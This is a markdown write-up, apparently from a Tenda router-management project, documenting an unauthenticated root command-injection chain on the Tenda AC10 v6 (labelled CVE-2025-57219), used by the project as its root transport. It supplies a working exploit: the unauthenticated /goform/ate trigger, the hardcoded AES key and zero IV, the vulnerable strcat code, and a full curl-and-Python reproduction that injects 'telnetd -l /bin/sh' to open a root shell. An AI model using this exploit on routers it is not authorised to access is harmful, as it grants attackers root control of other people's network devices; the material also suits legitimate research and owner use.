# 02 — Unauthenticated root RCE (ATE daemon)

**CVE-2025-57219** (as labeled by the PoC author) — unauthenticated activation of
the manufacturing/test (ATE) daemon, leading to command injection as **root**.

Tested on: Tenda AC10 v6, `ac10v6_V16.03.62.11(1381)_multi`.
Reference: Tenda RX3 `V16.03.13.11_multi` uses the same ATE framework.

## The chain

1. **Activate the ATE daemon (no auth):**
   `GET /goform/ate` → the httpd handler `TendaAte` runs `doSystemCmd("ate &")`,
   starting the factory ATE daemon as **root**, bound to `UDP/0.0.0.0:7329`.
   The response body is `load mfg success.`

2. **Encrypted command channel:** the ATE daemon decrypts every UDP datagram with
   **AES-128-CBC**, key `Tenda0123456789M`, 16-byte zero IV, zero padding, then
   dispatches the plaintext `"<command> <argument>"` against a fixed table.

3. **Command injection:** the `ifconfig` handler does
   ```c
   strcpy(buf, "ifconfig ");
   strcat(buf, arg);
   doSystemCmd(buf);          // /bin/sh -c "ifconfig <arg>"
   ```
   so the argument is handed to `/bin/sh` as root.

4. **Root shell:** inject
   `ifconfig lo; telnetd -l /bin/sh -p <port>;`
   → a root shell on TCP `<port>`.

The ATE daemon stays on UDP/7329 **until reboot**.

## Root transport in this project

The manager does not use a separate PoC binary. `src/tenda_ate.py` contains the
AES-128-CBC helpers, the IAC-stripping shell, and `AteClient`; `src/dash.py`
uses that transport for every `cfm` read/write and `/proc`/`iw` query. The
protocol can be reproduced manually with the snippet below.

Requires: `python3` + pycryptodome (falls back to the `openssl` CLI for AES).

## Minimal manual reproduction

```bash
# 1. start ATE
curl -s "http://192.168.0.1/goform/ate"        # -> "load mfg success."

# 2. send an AES-CBC encrypted "ifconfig <injection>" to UDP/7329
python3 - <<'EOF'
from Crypto.Cipher import AES
import socket
key=b"Tenda0123456789M"; iv=b"\x00"*16
pt=b"ifconfig lo;telnetd -l /bin/sh -p 2323;\x00"
pt+=b"\x00"*((16-len(pt)%16)%16)
pkt=AES.new(key,AES.MODE_CBC,iv).encrypt(pt)
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
s.sendto(pkt,("192.168.0.1",7329))
print(s.recvfrom(4096)[0].rstrip(b"\x00"))
EOF

# 3. root shell
telnet 192.168.0.1 2323
```

## Cleanup

```bash
killall telnetd
```
The ATE daemon (`ate`) is not persistent across reboot; it disappears on the
next boot.

## Notes

- The daemon replies with encrypted `success` for a valid command.
- The manager's transport kills spawned `telnetd` on shell reset/exit.
- The injection is `ifconfig <arg>` — any shell metacharacter in `<arg>` executes.
